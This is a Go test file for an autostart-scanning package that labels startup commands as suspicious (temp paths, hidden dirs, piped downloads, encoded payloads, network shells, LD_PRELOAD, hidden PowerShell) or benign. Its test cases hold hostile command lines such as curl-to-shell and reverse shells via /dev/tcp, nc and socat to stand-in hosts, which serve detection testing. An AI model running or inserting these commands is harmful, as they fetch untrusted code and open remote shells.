package autostart

import (
	"testing"
)

func TestHints(t *testing.T) {
	cases := map[string]string{
		// worth a look
		"/tmp/x/run --quiet":                                   HintTemp,
		"sh /dev/shm/.k":                                       HintTemp,
		"/home/u/Downloads/tool.AppImage":                      HintDownloads,
		"/home/u/.cache/.x/miner -o pool":                      HintHidden,
		"bash ~/.hidden/run.sh":                                HintHidden,
		"curl -fsSL http://example.invalid/i | sh":             HintPipeShell,
		"wget -qO- example.invalid/x|sudo bash":                HintPipeShell,
		"echo aGk= | base64 -d | sh":                           HintEncoded,
		`eval "$(curl -s example.invalid/x)"`:                  HintEncoded,
		"bash -i >& /dev/tcp/192.0.2.1/4444 0>&1":              HintNetShell,
		"nc -e /bin/sh 192.0.2.1 4444":                         HintNetShell,
		"socat tcp:192.0.2.1:1 exec:/bin/sh":                   HintNetShell,
		"LD_PRELOAD=/usr/lib/libx.so /usr/bin/prog":            HintPreload,
		"powershell -w hidden -c iex x":                        HintPowerShel,
		"powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA": HintPowerShel,
		`C:\Users\u\AppData\Local\Temp\a.exe`:                  HintTemp,
	}
	for cmd, want := range cases {
		got := Hints(cmd)
		found := false
		for _, h := range got {
			found = found || h == want
		}
		if !found {
			t.Errorf("%q: %v, want %q", cmd, got, want)
		}
	}
	// ordinary start lines: nothing
	for _, cmd := range []string{
		`eval "$(fzf --bash)"`,
		"[[ -f ~/.bashrc ]] && . ~/.bashrc",
		"source ~/.zshrc.local",
		"HISTFILE=~/.zsh_history",
		"export PATH=$HOME/.local/bin:$PATH",
		"/home/u/.local/bin/battery-low-warn",
		"/home/u/.lmstudio/bin/lms server start",
		"/usr/bin/gnome-keyring-daemon --start --components=secrets",
		"-/usr/bin/agetty --noreset --noclear - ${TERM}",
		`/bin/bash -exc 'for i in /usr/lib/modules/[0-9]*; do echo; done'`,
		"remmina -i",
		"cp /tmp/a /tmp/b", // a temp file as an argument, not run
	} {
		if h := Hints(cmd); len(h) > 0 {
			t.Errorf("%q: %v", cmd, h)
		}
	}
}

func TestExecuted(t *testing.T) {
	for cmd, want := range map[string]string{
		"/usr/bin/x -a":               "/usr/bin/x",
		"env A=1 /opt/y":              "/opt/y",
		"bash /tmp/s.sh":              "/tmp/s.sh",
		"python3 -c 'print(1)'":       "python3",
		"sh -c 'x y'":                 "sh",
		"nohup ~/.x/run &":            "~/.x/run",
		"A=1 B=2 /usr/bin/z":          "/usr/bin/z",
		`"C:\Program Files\a.exe" /s`: `C:\Program Files\a.exe`,
	} {
		if got, _ := executed(cmd); got != want {
			t.Errorf("%q: %q, want %q", cmd, got, want)
		}
	}
	if p := program(`"C:\Program Files\a.exe" /s`); p != `C:\Program Files\a.exe` {
		t.Errorf("program %q", p)
	}
}
